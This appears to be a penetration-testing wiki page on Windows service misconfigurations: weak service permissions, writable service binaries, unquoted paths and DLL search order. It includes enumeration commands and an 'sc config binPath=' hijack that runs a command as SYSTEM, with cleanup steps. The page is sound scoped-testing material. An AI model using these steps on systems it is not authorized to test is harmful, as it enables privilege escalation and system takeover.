---
description: Check weak Windows service permissions, writable binaries, unquoted paths, and elevated restart conditions.
icon: screwdriver-wrench
tags:
  - windows-services
  - service-permissions
  - unquoted-service-path
  - weak-service-dacl
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# Windows Service Misconfigurations

Services are one of the most common Windows privilege escalation paths because they often run as `LocalSystem` while pointing to files or permissions that normal users can influence.

## What to Confirm

Before changing anything, confirm four things:

* The service runs as a privileged account such as `LocalSystem`, `LocalService`, `NetworkService`, or a local/domain admin.
* You can modify the service configuration, service executable, or a parent path used during startup.
* You can restart the service, trigger the application, or wait for a reboot.
* The path and architecture match the payload or validation binary you intend to run.

## Enumerate Services

```cmd
sc query state= all
sc qc <service_name>
sc sdshow <service_name>
wmic service get name,displayname,startname,state,pathname
```

```powershell
Get-WmiObject Win32_Service |
  Select-Object Name,StartName,State,PathName |
  Sort-Object StartName,Name
```

## Weak Service Configuration

If your user can change the service binary path and the service runs elevated, point it to an authorized validation command first.

```cmd
sc qc <service_name>
sc config <service_name> binPath= "cmd /c whoami > C:\Windows\Temp\svc-check.txt"
sc stop <service_name>
sc start <service_name>
type C:\Windows\Temp\svc-check.txt
```

AccessChk is useful for reading service permissions in a clearer format:

```cmd
accesschk.exe /accepteula -uwcqv <user_or_group> <service_name>
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
```

Interesting rights include `SERVICE_CHANGE_CONFIG`, `SERVICE_START`, `SERVICE_STOP`, and broad write access for `Users`, `Authenticated Users`, or `Everyone`.

## Writable Service Binary

If the service executable is writable, keep a copy of the original file, replace it only in scope, and restore it after testing.

```cmd
sc qc <service_name>
icacls "C:\Path\To\Service.exe"
copy "C:\Path\To\Service.exe" C:\Windows\Temp\Service.exe.bak
```

```powershell
Get-Acl "C:\Path\To\Service.exe" | Format-List
```

## Unquoted Service Path

An unquoted path is interesting when it contains spaces and Windows can search a writable parent directory before reaching the real executable.

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\"
```

Example vulnerable shape:

```text
C:\Program Files\Vendor App\Service Folder\service.exe
```

Check each parent directory for write permissions:

```cmd
icacls "C:\"
icacls "C:\Program Files"
icacls "C:\Program Files\Vendor App"
```

Potential searched names include:

```text
C:\Program.exe
C:\Program Files\Vendor.exe
C:\Program Files\Vendor App\Service.exe
```

## DLL Search Order Issues

Some services load DLLs by name instead of full path. This becomes exploitable when a writable directory is searched before the legitimate DLL location.

```cmd
procmon.exe
```

Filter for:

```text
Process Name is <service.exe>
Result is NAME NOT FOUND
Path ends with .dll
```

## Automated Checks

```powershell
Import-Module .\PowerUp.ps1
Invoke-AllChecks
```

```cmd
winPEASx64.exe servicesinfo
```

## Cleanup

```cmd
sc config <service_name> binPath= "<original_binary_path>"
sc start <service_name>
del C:\Windows\Temp\svc-check.txt
```

## Key Points

* A writable service is only useful if it executes with higher privileges.
* Restart ability matters. Without it, note whether reboot or application usage will trigger the service.
* Service path findings should include the exact path, permission evidence, service account, and trigger condition.
